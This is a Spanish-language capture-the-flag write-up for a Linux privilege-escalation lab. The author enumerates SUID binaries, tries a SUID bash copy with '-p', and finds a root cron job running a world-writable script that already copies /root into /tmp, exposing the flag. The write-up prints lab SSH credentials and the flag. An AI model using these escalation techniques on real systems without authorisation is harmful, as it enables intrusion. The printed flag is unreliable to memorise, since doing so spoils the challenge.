
# Escalada en el Servidor

- CYVIAN
- Linux Privilege Escalation / SUID
- 300 puntos
- Kali

![Escalada en el Servidor](https://github.com/tzayadet/profile/blob/main/993935.jpg)

## 1. Conexión SSH

Desde Kali, conectamos al servidor:

```bash
ssh ctfuser@167.233.161.66 -p 8006
```

Contraseña: `novapass`

Comprobamos el acceso:

```bash
whoami
hostname
id
```

Resultado:

```text
ctfuser
34f999b31e9c
uid=1000(ctfuser) gid=1000(ctfuser) groups=1000(ctfuser)
```

Estamos dentro como usuario sin privilegios.

## 2. Enumeración SUID

Buscamos los archivos con el bit SUID activado:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Entre los resultados aparecen dos archivos que llaman la atención:

```text
/tmp/rootbash
/tmp/rootbash2
```

Comprobamos sus permisos:

```bash
ls -l /tmp/rootbash /tmp/rootbash2
```

Resultado:

```text
-rwsr-xr-x 1 root root 1396520 /tmp/rootbash
-rwsrwxrwx 1 root root 1396520 /tmp/rootbash2
```

Ambos pertenecen a root y tienen el bit SUID activado.

## 3. Comprobación de los binarios

Comparamos los hashes con Bash:

```bash
sha256sum /bin/bash /tmp/rootbash /tmp/rootbash2
```

Los tres archivos tienen el mismo hash:

```text
59474588a312b6b6e73e5a42a59bf71e62b55416b6c9d5e4a6e1c630c2a9ecd4
```

Probamos el primero:

```bash
/tmp/rootbash -p -c 'id'
```

El resultado sigue mostrando `uid=1000(ctfuser)`, por lo que descartamos esta vía.

## 4. Revisión de capabilities y cron

Comprobamos si hay capabilities especiales:

```bash
getcap -r / 2>/dev/null
```

No devuelve resultados.

Después revisamos las tareas programadas:

```bash
cat /etc/crontab
ls -la /etc/cron.*
```

Encontramos una tarea personalizada en `/etc/cron.d/cleanup`.

Consultamos su contenido:

```bash
cat /etc/cron.d/cleanup
```

Resultado:

```bash
* * * * * root /bin/bash /home/ctfuser/cleanup.sh
```

El script se ejecuta como root cada minuto. Comprobamos sus permisos:

```bash
ls -la /home/ctfuser/cleanup.sh
```

Resultado:

```text
-rwxrwxrwx 1 root root 1287 /home/ctfuser/cleanup.sh
```

Aquí está el problema: cualquier usuario puede modificar un script que se ejecuta con privilegios de root.

## 5. Análisis del script

Revisamos su contenido:

```bash
cat /home/ctfuser/cleanup.sh
```

Encontramos estas instrucciones:

```bash
install -d -m 0755 /tmp/murd0ck
cp -a /root/. /tmp/murd0ck/
chmod -R a+rX /tmp/murd0ck
```

El propio script copia el contenido de `/root` a `/tmp/murd0ck` y modifica los permisos para permitir su lectura.

## 6. Localización de la flag

Comprobamos el contenido del directorio:

```bash
ls -la /tmp/murd0ck
```

Buscamos los archivos:

```bash
find /tmp/murd0ck -maxdepth 3 -type f 2>/dev/null
```

Encontramos `flag.txt`.

Leemos su contenido:

```bash
cat /tmp/murd0ck/flag.txt
```

## 7. Flag

```text
CYVIAN{d24fb3af96cfba292c5d37fe515eca9f}
```

**Reto completado.**

## Conclusión

Recuperamos la flag mediante una tarea cron ejecutada como root que utilizaba un script con permisos de escritura para cualquier usuario.

El propio script copiaba el contenido de `/root` a un directorio accesible desde `/tmp`, dejando la flag expuesta.

No llegué a obtener una shell interactiva como root, pero sí pude recuperar la flag gracias a la exposición de información privilegiada.
